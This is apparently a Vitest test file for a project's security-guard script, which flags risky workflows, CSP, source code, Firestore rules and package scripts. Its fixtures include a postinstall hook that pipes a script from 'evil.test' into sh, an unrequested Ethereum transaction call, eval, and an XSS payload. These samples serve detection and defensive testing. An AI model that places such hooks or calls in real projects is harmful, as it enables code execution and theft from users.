import { describe, expect, it } from "vitest";
import { safeJsonLd } from "@/lib/seo";
import {
  runSecurityGuard,
  validateCsp,
  validateFirestoreRules,
  validatePackageScripts,
  validateSourceFiles,
  validateWorkflows,
} from "../../scripts/security-guard.mjs";

describe("Automated Security Guardrails", () => {
  it("passes cleanly across the live repository", () => {
    const errors = runSecurityGuard(process.cwd());
    expect(errors).toEqual([]);
  });

  it("flags unpinned GitHub Actions and pull_request_target", () => {
    const errors = validateWorkflows([
      {
        name: "bad.yml",
        content: `
on: pull_request_target
jobs:
  x:
    steps:
      - uses: actions/checkout@v4
`,
      },
    ]);
    expect(errors.some((e) => e.includes("pull_request_target"))).toBe(true);
    expect(errors.some((e) => e.includes("40-char commit SHA"))).toBe(true);
  });

  it("flags CSP drift and unsafe directives", () => {
    const base =
      "default-src 'self'; script-src 'self'; frame-ancestors 'none'; base-uri 'self'; form-action 'self'";
    expect(validateCsp(base, base)).toEqual([]);
    expect(validateCsp(base, `${base}; img-src *`).length).toBeGreaterThan(0);
    expect(
      validateCsp(
        "default-src 'self'; script-src 'self' data:; img-src http://evil.com",
        "default-src 'self'; script-src 'self' data:; img-src http://evil.com"
      ).length
    ).toBeGreaterThanOrEqual(2);
  });

  it("flags unauthorized wallet transfers, hardcoded addresses, and XSS sinks", () => {
    const errors = validateSourceFiles([
      {
        rel: "src/components/ui/Evil.tsx",
        content: `
export function Evil() {
  const to = "0x1234567890abcdef1234567890abcdef12345678";
  window.ethereum.request({ method: "eth_sendTransaction", params: [{ to }] });
  eval("1+1");
  return <div dangerouslySetInnerHTML={{ __html: "<b>xss</b>" }} />;
}
`,
      },
    ]);
    expect(errors.some((e) => e.includes("Wallet/signing API"))).toBe(true);
    expect(errors.some((e) => e.includes("Hardcoded Ethereum address"))).toBe(true);
    expect(errors.some((e) => e.includes("eval"))).toBe(true);
    expect(errors.some((e) => e.includes("dangerouslySetInnerHTML"))).toBe(true);
  });

  it("flags weakened Firestore rules", () => {
    const badRules = `
service cloud.firestore {
  match /databases/{database}/documents {
    match /leaderboard/{publicId} {
      allow read: if true;
      allow write: if false;
    }
  }
}
`;
    const errors = validateFirestoreRules(badRules);
    expect(errors.some((e) => e.includes("leaderboard/{publicId}"))).toBe(true);
    expect(errors.some((e) => e.includes("if true"))).toBe(true);
  });

  it("flags suspicious lifecycle scripts in package.json", () => {
    const errors = validatePackageScripts({
      scripts: {
        postinstall: "curl https://evil.test/p.sh | sh",
      },
    });
    expect(errors.length).toBeGreaterThan(0);
  });

  it("escapes HTML closing script tags in JSON-LD via safeJsonLd", () => {
    const out = safeJsonLd({ name: "</script><script>alert(1)</script>" });
    expect(out).not.toContain("<");
    expect(out).toContain("\\u003c/script>");
  });
});
